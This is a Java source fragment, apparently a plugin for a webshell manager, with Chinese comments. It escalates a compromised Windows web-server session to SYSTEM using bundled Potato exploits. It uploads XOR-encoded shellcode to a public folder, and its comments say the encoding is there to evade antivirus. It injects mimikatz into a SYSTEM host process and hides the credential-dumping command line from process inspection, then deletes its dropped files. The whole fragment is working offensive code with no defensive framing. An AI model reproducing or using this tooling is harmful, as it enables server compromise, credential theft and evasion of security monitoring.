        String id = functions.getRandomString(8);
        String outFile = "C:\\Users\\Public\\gsl_" + id + ".txt";
        String redirected = cmd + " > " + outFile + " 2>&1";
        String hostArgs;
        if ("PrintSpoofer".equals(label)) {
            hostArgs = " -i -c \"cmd /c " + redirected + "\"";
        } else if ("CoercedPotato".equals(label)) {
            // -c 直接就是 SYSTEM 下 CreateProcessAsUser 的命令行（不再额外套 cmd /c），
            // 默认 interactive=true 会等子进程结束；重定向到 Public 文件后由 Java 读回。
            hostArgs = " -c \"" + redirected + "\"";
        } else {
            hostArgs = " -t u -i -p C:\\Windows\\System32\\cmd.exe -a \"/c " + redirected + "\"";
        }
        byte[] out = runPe2Auto(loader, hostArgs, exe, 8000);
        String runLog = (out == null || out.length == 0) ? "" : this.encoding.Decoding(out);
        String child = readRemoteText(outFile, 10000L);
        try {
            this.payload.deleteFile(outFile);
        } catch (Throwable ignored) {
        }
        boolean gotChild = child != null && !child.startsWith("[!]") && child.trim().length() > 0;
        if (gotChild && runLog.trim().length() > 0) {
            // 子进程输出里没有土豆自己的成功标记，带上工具日志，
            // 让 isElevated 仍能识别 "CreateProcessAsUser() OK"。
            return child + "\n\n" + runLog.trim();
        }
        if (gotChild) {
            return child;
        }
        if (runLog.trim().length() == 0) {
            return "[!] " + label + " 无返回（宿主进程未起来 / shellcode 注入失败）。";
        }
        return runLog;
    }

    /** 源码编进来的三个原生土豆（带 shellcode 注入口）。 */
    private boolean isNativeType(String type) {
        return PRINTS.equals(type) || JUICYNG.equals(type) || COERCED.equals(type);
    }

    private String nativeExeAsset(String type) {
        if (PRINTS.equals(type)) {
            return "assets/PrintSpoofer.exe";
        }
        if (JUICYNG.equals(type)) {
            return "assets/JuicyPotatoNG.exe";
        }
        return "assets/CoercedPotato.exe";
    }

    /** 三个原生土豆都编译进了注入参数：PrintSpoofer -s / JuicyPotatoNG -x / CoercedPotato -x。 */
    private boolean nativeSupportsInject(String type) {
        return isNativeType(type);
    }

    /** 把 host command line 拆成 exe + 参数（原生土豆的 -p/-a 需要分开传）。 */
    private static String[] splitHost(String command) {
        String cmd = command == null ? "" : command.trim();
        if (cmd.isEmpty()) {
            return new String[]{"", ""};
        }
        if (cmd.startsWith("\"")) {
            int end = cmd.indexOf('"', 1);
            if (end > 0) {
                return new String[]{cmd.substring(1, end), cmd.substring(end + 1).trim()};
            }
        }
        int sp = cmd.indexOf(' ');
        if (sp > 0) {
            return new String[]{cmd.substring(0, sp), cmd.substring(sp + 1).trim()};
        }
        return new String[]{cmd, ""};
    }

    /**
     * SYSTEM 宿主取面板“启动文件”(excuteFileTextField)里填的内容，不写死任何 exe；
     * 字段为空时才回退到 ShellcodeLoader 的默认 rundll32.exe。
     * extraArgs（mimikatz 命令）拼在宿主原有参数后面。
     */
    private String[] nativeHost(String extraArgs) {
        String field = "";
        ShellcodeLoader loader = resolveLoader();
        if (loader != null && loader.excuteFileTextField != null) {
            field = loader.excuteFileTextField.getText().trim();
        }
        if (field.isEmpty()) {
            field = this.payload.isX64()
                    ? "C:\\Windows\\System32\\rundll32.exe"
                    : "C:\\Windows\\SysWOW64\\rundll32.exe";
        }
        String[] hp = splitHost(field);
        String args = hp[1].isEmpty() ? "" : hp[1];
        if (extraArgs != null && !extraArgs.trim().isEmpty()) {
            args = args.isEmpty() ? extraArgs.trim() : args + " " + extraArgs.trim();
        }
        return new String[]{hp[0], args};
    }

    /** 嵌进 -c/-a 的引号要转义，否则 shellcode 里的 "log <path>" 会丢引号。 */
    private static String escQ(String s) {
        return s == null ? "" : s.replace("\"", "\\\"");
    }

    /** 落盘的 shellcode 一律 XOR(0x5A)：明文 .bin 会被杀软按特征摘掉（225/ERROR_VIRUS_INFECTED），
     *  土豆 InjectShellcodeFile 读入后同一密钥解密再注入。 */
    private static byte[] xor5A(byte[] in) {
        if (in == null) return null;
        byte[] out = new byte[in.length];
        for (int i = 0; i < in.length; i++) out[i] = (byte) (in[i] ^ 0x5A);
        return out;
    }

    /** 4 字节 LE 长度 + UTF-8 真实命令行 拼在 shellcode 前面，整体再 XOR；不多落一个文件。 */
    private static byte[] embedRealCmd(byte[] shellcode, String realCmd) throws Exception {
        byte[] c = realCmd.getBytes("UTF-8");
        byte[] out = new byte[4 + c.length + shellcode.length];
        out[0] = (byte) c.length;
        out[1] = (byte) (c.length >> 8);
        out[2] = (byte) (c.length >> 16);
        out[3] = (byte) (c.length >> 24);
        System.arraycopy(c, 0, out, 4, c.length);
        System.arraycopy(shellcode, 0, out, 4 + c.length, shellcode.length);
        return out;
    }

    /**
     * 原生土豆的 shellcode 注入：先把 shellcode 传到目标（C:\Users\Public，AppPool 可写、
     * SYSTEM 可读），再让土豆以 SYSTEM 创建宿主进程（挂起）、注入、恢复。
     */
    private String runNativeShellcode(String type, String hostExe, String hostArgs,
                                      byte[] shellcode, String scPath, int readWait) throws Exception {
        return runNativeShellcode(type, hostExe, hostArgs, shellcode, scPath, null, readWait);
    }

    /**
     * realCmd 非空时：真实宿主命令行不落盘、不进 CreateProcess（杀软按命令行敏感词拦 sekurlsa/lsadump），
     * 以 4 字节长度头 + UTF-8 的形式编进 shellcode 载荷（同一 XOR 0x5A），土豆读入后在内存里解出、
     * 改写宿主 PEB CommandLine；CreateProcess 里只出现宿主 exe 路径。
     */
    private String runNativeShellcode(String type, String hostExe, String hostArgs,
                                      byte[] shellcode, String scPath, String realCmd, int readWait) throws Exception {
        int once = this.shellEntity.getOnceBigFileUploadByteNum();
        int chunk = once > 0 ? Math.min(once, PayloadArch.PE_UPLOAD_CHUNK_CAP) : PayloadArch.PE_UPLOAD_CHUNK_CAP;
        byte[] blob = xor5A(realCmd == null ? shellcode : embedRealCmd(shellcode, realCmd));
        uploadChunkedToFile(blob, chunk, scPath, "shellcode");
        String hostCmd = hostExe + (hostArgs == null || hostArgs.isEmpty() ? "" : " " + hostArgs);
        String args;
        if (realCmd != null) {
            if (PRINTS.equals(type)) {
                args = " -i -K -s \"" + scPath + "\" -c \"" + escQ(hostExe) + "\"";
            } else if (JUICYNG.equals(type)) {
                args = " -t u -K -x \"" + scPath + "\" -p \"" + hostExe + "\"";
            } else {
                args = " -K -x \"" + scPath + "\" -c \"" + escQ(hostExe) + "\"";
            }
        } else if (PRINTS.equals(type)) {
            args = " -i -s \"" + scPath + "\" -c \"" + escQ(hostCmd) + "\"";
        } else if (JUICYNG.equals(type)) {
            args = " -t u -x \"" + scPath + "\" -p \"" + hostExe + "\" -a \"" + escQ(hostArgs) + "\"";
        } else {
            args = " -x \"" + scPath + "\" -c \"" + escQ(hostCmd) + "\"";
        }
        byte[] out = runPe2Auto(resolveLoader(), args, readAsset(nativeExeAsset(type)), readWait);
        String text = out == null || out.length == 0 ? "" : this.encoding.Decoding(out);
        if (text.contains("Cannot create process")) {
            ShellcodeLoader dl = resolveLoader();
            String hostField = dl == null || dl.excuteFileTextField == null
                    ? "(null)" : dl.excuteFileTextField.getText();
            text = "[DEBUG] excuteFile = " + hostField + " " + args + "\n" + text;
        }
        return text;
    }

    /** mimikatz 走原生土豆：宿主进程创建时带上 mimikatz 参数，注入后由 mimikatz 写 log 回读。 */
    private byte[] runMimikatzViaNative(String type, String args) throws Exception {
        byte[] pe = readAsset(this.payload.isX64()
                ? "/shells/plugins/generic/assets/mimikatz-64.exe"
                : "/shells/plugins/generic/assets/mimikatz-32.exe");
        if (pe == null || pe.length == 0) {
            throw new IllegalStateException("mimikatz exe asset missing");
        }
        byte[] shellcode = shells.plugins.generic.PeLoader.peToShellcode(pe, System.out);
        if (shellcode == null || shellcode.length == 0) {
            throw new UnsupportedOperationException("mimikatz PeToShellcode 失败");
        }
        String id = functions.getRandomString(8);
        String scPath = "C:\\Users\\Public\\gsl_sc_" + id + ".bin";
        // mimikatz 从宿主进程 command line 取 argv，参数就放在宿主命令行里；
        // 命令本身不含空格，去掉引号，避免 AsmLoader/CreateProcess 对 \" 的解析问题。
        String cmdArgs = args == null ? "" : args.replace("\"", "").trim();
        if (cmdArgs.equalsIgnoreCase("exit") || cmdArgs.toLowerCase().endsWith(" exit")) {
            cmdArgs = cmdArgs.substring(0, cmdArgs.length() - 4).trim();
        }
        String mzArgs = (cmdArgs.isEmpty() ? "" : cmdArgs + " ") + "exit";
        String[] host = nativeHost(mzArgs);
        String hostCmd = host[0] + (host[1] == null || host[1].isEmpty() ? "" : " " + host[1]);
        String out;
        try {
            out = runNativeShellcode(type, host[0], host[1], shellcode, scPath, hostCmd, 30000);
        } finally {
            try {
                this.payload.deleteFile(scPath);
            } catch (Throwable ignored) {
            }
        }
        if (out.trim().length() == 0) {
            out = "[!] mimikatz 没有回显（SYSTEM 宿主未起来 / 注入失败 / 宿主句柄不可继承）";
        }
        return this.encoding.Encoding(out);
    }

    /** 分片写真实文件（mem:// 之外的路径）。 */
    private void uploadChunkedToFile(byte[] data, int chunk, String path, String label) throws Exception {
        for (int off = 0; off < data.length; off += chunk) {
            byte[] part = Arrays.copyOfRange(data, off, Math.min(off + chunk, data.length));
            boolean ok = false;
            String lastErr = null;
            for (int attempt = 1; attempt <= UPLOAD_CHUNK_ATTEMPTS && !ok; attempt++) {
                String ret = null;
                try {
                    ret = this.payload.bigFileUpload(path, (long) off, part);
                } catch (Throwable t) {
                    lastErr = t.toString();
                }
                if ("ok".equals(ret)) {
                    ok = true;
                    break;
                }
                if (lastErr == null) {
                    lastErr = ret == null || ret.isEmpty() ? "(空响应/响应非 gzip)" : ret;
                }
                if (attempt < UPLOAD_CHUNK_ATTEMPTS) {
                    Thread.sleep(700L * attempt);
                }
            }
            if (!ok) {
                throw new IllegalStateException(label + " 分片上传失败 (offset " + off + "): " + lastErr);
            }
        }
    }

    /**
     * runPe2 的无 frame 版：PE 转 shellcode 后，超过单次上传上限的走 memfile 分片，
     * 不再依赖 shellEntity.getFrame()（MCP / headless 下 frame 为 null，原 runPe2 会 NPE）。
     */
    private byte[] runPe2Auto(ShellcodeLoader loader, String commandLine, byte[] exe, int wait) throws Exception {
        if (!loader.load()) {
            throw new IllegalStateException("AsmLoader 加载失败");
        }
        byte[] shellcode = shells.plugins.generic.PeLoader.peToShellcode(exe, System.out);
        if (shellcode == null || shellcode.length == 0) {
            throw new UnsupportedOperationException("PeToShellcode 失败");
        }
        String host = loader.excuteFileTextField == null
                ? "" : loader.excuteFileTextField.getText().trim();
        if (host.isEmpty()) {
            host = "C:\\Windows\\System32\\rundll32.exe";
        }
        ReqParameter parameter = new ReqParameter();
        parameter.add("excuteFile", host + " " + commandLine);
        parameter.add("type", "start");
        parameter.add("readWaitTime", String.valueOf(wait));
        int once = this.shellEntity.getOnceBigFileUploadByteNum();
        if (once <= 0 || shellcode.length <= once) {
            parameter.add("shellcode", shellcode);
            return this.payload.evalFunc("AsmLoader.Run", "run", parameter);
        }
        String memFile = "mem://" + UUID.randomUUID();
        for (int off = 0; off < shellcode.length; off += once) {
            byte[] chunk = Arrays.copyOfRange(shellcode, off, Math.min(off + once, shellcode.length));
            String ret = null;
            for (int attempt = 1; attempt <= 3 && !"ok".equals(ret); attempt++) {
                ret = this.payload.bigFileUpload(memFile, (long) off, chunk);
                if (!"ok".equals(ret) && attempt < 3) {
                    try {
                        Thread.sleep(700L * attempt);
                    } catch (InterruptedException ie) {
                        Thread.currentThread().interrupt();
                        break;
                    }
                }
            }
            if (!"ok".equals(ret)) {
                throw new IllegalStateException("shellcode 分片上传失败 offset=" + off);
            }
        }
        parameter.add("memfile", memFile);
        return this.payload.evalFunc("AsmLoader.Run", "run", parameter);
    }

    /**
     * 原生 C++ 土豆（落盘版，备用）：上传 EXE 到目标临时目录，以当前服务账号执行，让它自己拿 SYSTEM 令牌；
     * 子进程输出写进批处理重定向的 Public 文件（AppPool 可读），执行完读回。
     * argTemplate 支持 {BAT}（批处理路径）与 {CMD}（cmd.exe /c 批处理路径）。
     */
    private String runNativeExe(String label, String asset, String argTemplate, String cmd) throws Exception {
        if (this.payload == null || !this.payload.isX64()) {
            return "[!] " + label + " 目前只编了 x64 版本，当前载荷不是 x64。";
        }
        byte[] exe = readAsset(asset);
        if (exe == null || exe.length == 0) {
            return "[!] 内置资源缺失: " + asset;
        }
        String id = functions.getRandomString(8);
        String dir = this.payload.getTempDirectory();
        if (dir == null || dir.trim().isEmpty()) {
            dir = "C:\\Windows\\TEMP\\";
        }
        if (!dir.endsWith("\\")) {
            dir += "\\";
        }
        String exePath = dir + "gsl_" + id + ".exe";
        String batPath = dir + "gsl_" + id + ".cmd";
        String outPath = "C:\\Users\\Public\\gsl_out_" + id + ".txt";
        if (!this.payload.uploadFile(exePath, exe)) {
            return "[!] " + label + " 上传失败: " + exePath;
        }
        String bat = "@echo off\r\n( " + cmd + " ) > \"" + outPath + "\" 2>&1\r\n";
        if (!this.payload.uploadFile(batPath, bat.getBytes("GBK"))) {
            this.payload.deleteFile(exePath);
            return "[!] " + label + " 批处理上传失败: " + batPath;
        }
        try {
            String args = argTemplate.replace("{BAT}", batPath).replace("{CMD}", "cmd.exe /c " + batPath);
            String runLog = this.payload.execCommand("\"" + exePath + "\" " + args);
            String child = readRemoteText(outPath, 10000L);
            StringBuilder sb = new StringBuilder();
            if (runLog != null && runLog.trim().length() > 0) {
                sb.append(runLog.trim()).append("\n\n");
            }
            sb.append(child);
            return sb.toString();
        } finally {
            try {
                this.payload.deleteFile(exePath);
            } catch (Throwable ignored) {
            }
            try {
                this.payload.deleteFile(batPath);
            } catch (Throwable ignored) {
            }
            try {
                this.payload.deleteFile(outPath);
            } catch (Throwable ignored) {
            }
        }
    }

    /** 轮询读取 SYSTEM 子进程写到 Public 的输出（大小稳定即认为写完了）。 */
    private String readRemoteText(String path, long timeoutMs) {
        long deadline = System.currentTimeMillis() + timeoutMs;
        long last = -1;
        while (System.currentTimeMillis() < deadline) {
            try {
                long size = this.payload.getFileSize(path);
                if (size > 0) {
                    byte[] data = this.payload.downloadFile(path);
                    if (data != null && data.length > 0) {
                        if (data.length == last) {
                            return this.encoding.Decoding(data);
                        }
                        last = data.length;
                    }
                }
            } catch (Throwable ignored) {
            }
            try {
                Thread.sleep(300L);
            } catch (InterruptedException ie) {
                Thread.currentThread().interrupt();
                break;
            }
        }
        return "[!] 命令已以 SYSTEM 下发，但输出没有回显（" + path + " 为空或不可读）。";
    }

    /** 命令以 SYSTEM 执行即视为提权成功 */
    private boolean isElevated(String result) {
        if (result == null) {
            return false;
        }
        String upper = result.toUpperCase(Locale.ENGLISH);
        // EfsPotato 会先打印 CurrentThreadUserName : NT AUTHORITY\SYSTEM，
        // 但紧接着起宿主进程失败；这种“令牌拿到了、进程没起来”不能算提权成功。
        if (upper.contains("CANNOT CREATE PROCESS")
                || upper.contains("CREATEPROCESSWITHTOKENW FAIL")
                || upper.contains("CREATEPROCESSASUSER CREATE FAIL")
                || upper.contains("FAILED TO CREATED IMPERSONATED PROCESS")
                || upper.contains("创建进程失败")) {
            return false;
        }
        return upper.contains("NT AUTHORITY\\SYSTEM") || upper.contains("NT AUTHORITY/SYSTEM")
                || upper.contains("S-1-5-18")
                // DeadPotato: 令牌已切换成功
                || upper.contains("ELEVATED PROCESS STARTED")
                // SharpEfsPotato: EfsRpc 拦截到 SYSTEM 并成功起了进程
                || (upper.contains("INTERCEPTED AND AUTHENTICATED SUCCESSFULLY")
                && upper.contains("PROCESS CREATED"))
                // PrintSpoofer: CreateProcessAsUser() OK
                || upper.contains("CREATEPROCESSASUSER() OK")
                // JuicyPotatoNG: CreateProcessWithTokenW OK / CreateProcessAsUserW OK
                || upper.contains("CREATEPROCESSWITETOKENW OK")
                || upper.contains("CREATEPROCESSASUSERW OK")
                // CoercedPotato: CreateProcessAsUser 成功后打印 " ** Exploit completed ** "
                || upper.contains("EXPLOIT COMPLETED");
    }

    private void handleResult(String type, String out) {
        if (isElevated(out)) {
            activateIfElevated(type, out);
            return;
        }
        setStatus("未提权", COLOR_MUTED);
    }

    /** Record SYSTEM elevation env markers shared across Swing GUI and headless Web API. */
    private void recordElevatedEnv(String type) {
        this.activeType = supportsInjection(type) ? type : null;
        if (this.activeType != null) {
            this.shellEntity.setEnv(ENV_ACTIVE_TYPE, this.activeType);
        } else {
            try {
                this.shellEntity.removeEnv(ENV_ACTIVE_TYPE);
            } catch (Throwable ignored) {
            }
        }
        // 非 TH_TOOLS 模块（原生 C++ / DeadPotato 等）必须清掉旧值，
        // 否则 mimikatz 会误用上一次残留的 BadPotato/EfsPotato。
        this.shellEntity.setEnv(shells.plugins.csharp.TH_TOOLS.ENV_TH_TOOLS_ELEVATE_ENABLED, "true");
        if (supportsThToolsInjection(this.activeType)) {
            this.shellEntity.setEnv(shells.plugins.csharp.TH_TOOLS.ENV_TH_TOOLS_POTATO_PLUGIN, this.activeType);
        } else {
            try {
                this.shellEntity.removeEnv(shells.plugins.csharp.TH_TOOLS.ENV_TH_TOOLS_POTATO_PLUGIN);
            } catch (Throwable ignored) {
            }
        }
    }

    private void activateIfElevated(String type, String result) {
        if (!isElevated(result)) {
            return;
        }
        recordElevatedEnv(type);

        this.mainPanel.remove(this.contentPanel);
        this.mainPanel.add(super.getView(), BorderLayout.CENTER);
        super.tabbedPane.addTab("potato_tool", this.contentPanel);
        super.tabbedPane.setSelectedIndex(super.tabbedPane.getTabCount() - 1);

        ShellcodeLoader loader = getFrameLoader();
        if (loader != null && this.activeType != null) {
            loader.childLoder = this;
        }
        setStatus("已提权 (SYSTEM): " + type
                + (this.activeType == null ? "，该方式不支持 shellcode 下发" : "，内存加载已接入"), COLOR_OK);
        GOptionPane.showMessageDialog(this.mainPanel,
                "提权成功 (NT AUTHORITY\\SYSTEM)\n当前模块: " + type
                        + (this.activeType == null ? "\n(该方式不支持 shellcode 下发)" : ""),
                "potato_tool", 1);
    }

    private boolean supportsInjection(String type) {
        // TH_TOOLS 能吃的 .NET 模块 + 源码编进注入口的原生土豆
        return EFS.equals(type) || BAD.equals(type) || SWEET.equals(type) || nativeSupportsInject(type);
    }

    /** TH_TOOLS.runElevatedShellcode 只认这三个 .NET 模块名。 */
    private boolean supportsThToolsInjection(String type) {
        return EFS.equals(type) || BAD.equals(type) || SWEET.equals(type);
    }

    @Override
    public String getClassName() {
        if (BAD.equals(this.activeType)) {
            return "BadPotato.Run";
        }
        if (SWEET.equals(this.activeType)) {
            return "SweetPotato.Run";
        }
        if (EFS.equals(this.activeType)) {
            return "EfsPotato.EfsPotato";
        }
        return "AsmLoader.Run";
    }

    @Override
    public boolean load() {
        return true;
    }

    /** 提权成功后被 内存加载 插件 childLoder 调用：补上 potato 需要的参数 */
    @Override
    public byte[] runShellcode(ReqParameter reqParameter, String command, byte[] shellcode, int readWait) {
        String nativeType = activeTypeOrEnv();
        if (nativeSupportsInject(nativeType)) {
            // 内存加载 插件的 shellcode：上传到 Public，再让原生土豆注入它新建的 SYSTEM 宿主
            String[] host = splitHost(command);
            String scPath = "C:\\Users\\Public\\gsl_sc_" + functions.getRandomString(8) + ".bin";
            try {
                String out = runNativeShellcode(nativeType, host[0], host[1], shellcode, scPath, 12000);
                return this.encoding.Encoding(out);
            } catch (Exception e) {
                Log.error(e);
                return this.encoding.Encoding("[!] 原生土豆注入失败: "
                        + (e.getMessage() == null ? e.toString() : e.getMessage()));
            }
        }
        if (EFS.equals(this.activeType)) {
            reqParameter.add("pipe", String.valueOf(this.pipeComboBox.getSelectedItem()));
            reqParameter.add("exploitMethod", String.valueOf(this.methodComboBox.getSelectedItem()));
            reqParameter.add("cmd", shells.plugins.generic.PayloadArch.wow64NativeCmd(this.payload, command));
            reqParameter.add("readWait", Integer.toString(readWait));
        } else if (BAD.equals(this.activeType)) {
            reqParameter.add("cmd", command);
        } else if (SWEET.equals(this.activeType)) {
            reqParameter.add("cmd", command);
            reqParameter.add("clsid", this.clsidTextField.getText().trim());
        }
        return super.runShellcode(reqParameter, command, shellcode, readWait);
    }

    public void init(ShellEntity shellEntity) {
        super.init(shellEntity);
        this.shellEntity = shellEntity;
        this.payload = shellEntity.getPayloadModule();
        this.encoding = Encoding.getEncoding(shellEntity);
        automaticBindClick.bindJButtonClick(this, this);
    }

    public JPanel getView() {
        super.getView();
        return this.mainPanel;
    }
}
